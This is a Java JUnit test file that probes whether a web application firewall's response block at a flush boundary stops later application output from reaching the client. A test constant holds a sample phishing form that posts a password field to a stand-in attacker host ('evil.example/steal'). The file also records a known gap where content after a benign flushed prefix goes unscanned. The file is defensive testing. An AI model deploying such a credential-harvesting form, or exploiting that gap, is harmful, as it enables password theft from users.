package com.openweb.owc.tests;

import static org.assertj.core.api.Assertions.assertThat;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.Arrays;

import jakarta.servlet.http.HttpServlet;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;

import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import com.openweb.owc.bootstrap.OwcServer;
import com.openweb.owc.bootstrap.OwcServerBuilder;
import com.openweb.owc.core.lifecycle.LifecycleState;

/**
 * R8-C1 probe: WAF bounded-buffer boundary BLOCK + application continuing to write after the flush.
 *
 * <p>At an explicit flush (or over-cap boundary) whose buffered prefix matches a response rule,
 * {@code WafManager.scanResponse} calls {@code response.prepareForErrorDispatch()} + {@code WafBlockResponse.write(403)},
 * then {@code ResponseImpl.flushToConnector} returns true and the servlet keeps running. What happens to
 * bytes the application writes AFTER the block point?
 * Expected (secure): 403 WAF block page only; application bytes written after the block must not be appended /
 * streamed to the client. Actual is probed here.</p>
 */
class R8CrossWafBoundaryBlockProbeTest {

    @TempDir
    Path tempDir;

    private OwcServer server;

    private static final String PHISH = "<html><body><form method=\"post\" action=\"https://evil.example/steal\">"
            + "<input name=\"pwd\"></form>";

    public static class FlushPhishSmallServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            java.io.OutputStream os = resp.getOutputStream();
            os.write(PHISH.getBytes(StandardCharsets.UTF_8));
            os.flush(); // boundary: prefix contains phish -> WAF blocks (403 + block page written)
            // application does not know it was blocked and keeps writing a small amount
            os.write("AFTER-BLOCK-SECRET-DATA".getBytes(StandardCharsets.UTF_8));
        }
    }

    public static class FlushPhishBigServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            java.io.OutputStream os = resp.getOutputStream();
            os.write(PHISH.getBytes(StandardCharsets.UTF_8));
            os.flush(); // boundary: block
            // keep writing > bufferSize (8192) bytes -> afterBodyWrite -> flushToConnector(false)
            byte[] chunk = new byte[16 * 1024];
            Arrays.fill(chunk, (byte) 'Z');
            os.write("AFTER-BLOCK-BIG-DATA:".getBytes(StandardCharsets.UTF_8));
            os.write(chunk);
        }
    }

    public static class FlushBenignThenPhishServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            java.io.OutputStream os = resp.getOutputStream();
            os.write("<html><body><h1>benign prefix</h1>".getBytes(StandardCharsets.UTF_8));
            os.flush(); // boundary: prefix benign -> switch to streaming, later bytes not scanned
            os.write(PHISH.getBytes(StandardCharsets.UTF_8));
            os.write("</body></html>".getBytes(StandardCharsets.UTF_8));
        }
    }

    @AfterEach
    void tearDown() throws Exception {
        if (server != null) {
            if (server.getState() == LifecycleState.STARTED) {
                server.stop();
            }
            if (server.getState() != LifecycleState.DESTROYED) {
                server.destroy();
            }
            server = null;
        }
    }

    private void start(String wafJson) throws Exception {
        Path conf = tempDir.resolve("conf");
        Files.createDirectories(conf);
        Path cfg = conf.resolve("server.json");
        Files.writeString(cfg, "{ \"waf\": " + wafJson + " }", StandardCharsets.UTF_8);
        server = OwcServerBuilder.create().baseDir(tempDir).configFile(cfg).port(0)
                .webapp(ctx -> {
                    ctx.addServlet("small", FlushPhishSmallServlet.class).addMapping("/small");
                    ctx.addServlet("big", FlushPhishBigServlet.class).addMapping("/big");
                    ctx.addServlet("benignphish", FlushBenignThenPhishServlet.class).addMapping("/benignphish");
                }).start();
    }

    private static final String BLOCK_CFG = """
            { "enabled": true, "mode": "block", "anomalyThreshold": 4,
              "response": { "enabled": true, "crs": true, "phishing": true } }
            """;

    @Test
    void appWritesAfterBoundaryBlock() throws Exception {
        start(BLOCK_CFG);
        try (H2TestClient client = new H2TestClient(server.port())) {
            client.connectPriorKnowledge();

            client.sendGet(1, "/small");
            H2TestClient.Response small = client.awaitEnd(1, 8_000);
            System.out.println("[R8-BLK] small: status=" + small.status + " len=" + small.body.size()
                    + " hdr=" + small.header("x-owc-waf")
                    + " hasBlockPage=" + small.bodyText().contains("blocked by OWC WAF")
                    + " hasAfterBlock=" + small.bodyText().contains("AFTER-BLOCK-SECRET-DATA")
                    + " hitCount=" + count(small.bodyText(), "AFTER-BLOCK-SECRET-DATA")
                    + " bodyTail=" + tail(small.bodyText(), 80));

            client.sendGet(3, "/big");
            H2TestClient.Response big = client.awaitEnd(3, 8_000);
            System.out.println("[R8-BLK] big: status=" + big.status + " len=" + big.body.size()
                    + " hdr=" + big.header("x-owc-waf") + " rst=" + big.rstError + " end=" + big.endStream
                    + " hasBlockPage=" + big.bodyText().contains("blocked by OWC WAF")
                    + " hasAfterBlock=" + big.bodyText().contains("AFTER-BLOCK-BIG-DATA")
                    + " zCount=" + count(big.bodyText(), "Z"));

            client.sendGet(5, "/benignphish");
            H2TestClient.Response bp = client.awaitEnd(5, 8_000);
            System.out.println("[R8-BLK] benign-then-phish: status=" + bp.status + " len=" + bp.body.size()
                    + " hdr=" + bp.header("x-owc-waf") + " hasPhish=" + bp.bodyText().contains("evil.example")
                    + " end=" + bp.endStream + " rst=" + bp.rstError);

            String log = "";
            Path logFile = tempDir.resolve("logs/waf.log");
            if (Files.exists(logFile)) {
                log = Files.readString(logFile, StandardCharsets.UTF_8);
            }
            System.out.println("[R8-BLK] log has RESPONSE-SKIP=" + log.contains("RESPONSE-SKIP")
                    + " lines=" + log.lines().count());
            log.lines().forEach(l -> System.out.println("[R8-BLK-LOG] " + l));

            // R8-CROSS-01 修复后：边界 block 必须封口 —— 403 仅含 WAF block 页，应用后续写入全部丢弃，
            // 不得追加 body、不得重开流式（end=true、rst=-1）。
            assertThat(small.status).isEqualTo(403);
            assertThat(small.header("x-owc-waf")).isEqualTo("blocked");
            assertThat(small.bodyText()).contains("blocked by OWC WAF");
            assertThat(small.bodyText()).doesNotContain("AFTER-BLOCK-SECRET-DATA");
            assertThat(small.body.size()).as("403 = WAF block page only (no appended app data)").isLessThanOrEqualTo(512);
            assertThat(small.endStream).isTrue();
            assertThat(small.rstError).isEqualTo(-1);

            assertThat(big.status).isEqualTo(403);
            assertThat(big.header("x-owc-waf")).isEqualTo("blocked");
            assertThat(big.bodyText()).contains("blocked by OWC WAF");
            assertThat(big.bodyText()).doesNotContain("AFTER-BLOCK-BIG-DATA");
            assertThat(count(big.bodyText(), "Z")).as("16KiB post-block app data must be discarded").isZero();
            assertThat(big.body.size()).as("403 = WAF block page only (no streamed app data)").isLessThanOrEqualTo(512);
            assertThat(big.endStream).isTrue();
            assertThat(big.rstError).isEqualTo(-1);

            // 设计内边界（RESPONSE-SKIP）：良性前缀 flush 后切流，后续钓鱼不扫描 → 200 + 原 body。
            assertThat(bp.status).isEqualTo(200);
            assertThat(bp.bodyText()).contains("evil.example");
            assertThat(bp.endStream).isTrue();
            assertThat(log).contains("RESPONSE-SKIP");
        }
    }

    private static int count(String s, String sub) {
        int n = 0;
        int i = 0;
        while ((i = s.indexOf(sub, i)) >= 0) {
            n++;
            i += sub.length();
        }
        return n;
    }

    private static String tail(String s, int n) {
        String r = s.replace("\n", "|").replace("\r", "");
        return r.length() <= n ? r : r.substring(r.length() - n);
    }

    @Test
    void detectModeFlushBoundarySetsHeadersBeforeStreamingStarts() throws Exception {
        start("""
                { "enabled": true, "mode": "detect", "anomalyThreshold": 4,
                  "response": { "enabled": true, "crs": true, "phishing": true } }
                """);
        try (H2TestClient client = new H2TestClient(server.port())) {
            client.connectPriorKnowledge();
            client.sendGet(1, "/small");
            H2TestClient.Response r = client.awaitEnd(1, 8_000);
            System.out.println("[R8-DETFLUSH] status=" + r.status + " len=" + r.body.size()
                    + " hdr=" + r.header("x-owc-waf") + " reqId=" + (r.header("x-owc-request-id") != null)
                    + " hasPhish=" + r.bodyText().contains("evil.example")
                    + " hasAfter=" + r.bodyText().contains("AFTER-BLOCK-SECRET-DATA"));
            String log = "";
            Path logFile = tempDir.resolve("logs/waf.log");
            if (Files.exists(logFile)) {
                log = Files.readString(logFile, StandardCharsets.UTF_8);
            }
            System.out.println("[R8-DETFLUSH] log detected=" + log.contains("\"action\":\"detected\"")
                    + " skip=" + log.contains("RESPONSE-SKIP"));
            log.lines().forEach(l -> System.out.println("[R8-DETFLUSH-LOG] " + l));
            // detect 不 block：200 + detected/request-id 头（边界时点头尚未发出，晚补有效）+ 原 body 完整；
            // 边界后应用继续写不封口（detect 语义）。
            assertThat(r.status).isEqualTo(200);
            assertThat(r.header("x-owc-waf")).isEqualTo("detected");
            assertThat(r.header("x-owc-request-id")).isNotBlank();
            assertThat(r.bodyText()).contains("evil.example").contains("AFTER-BLOCK-SECRET-DATA");
            assertThat(log).contains("\"action\":\"detected\"").contains("RESPONSE-SKIP");
        }
    }
}
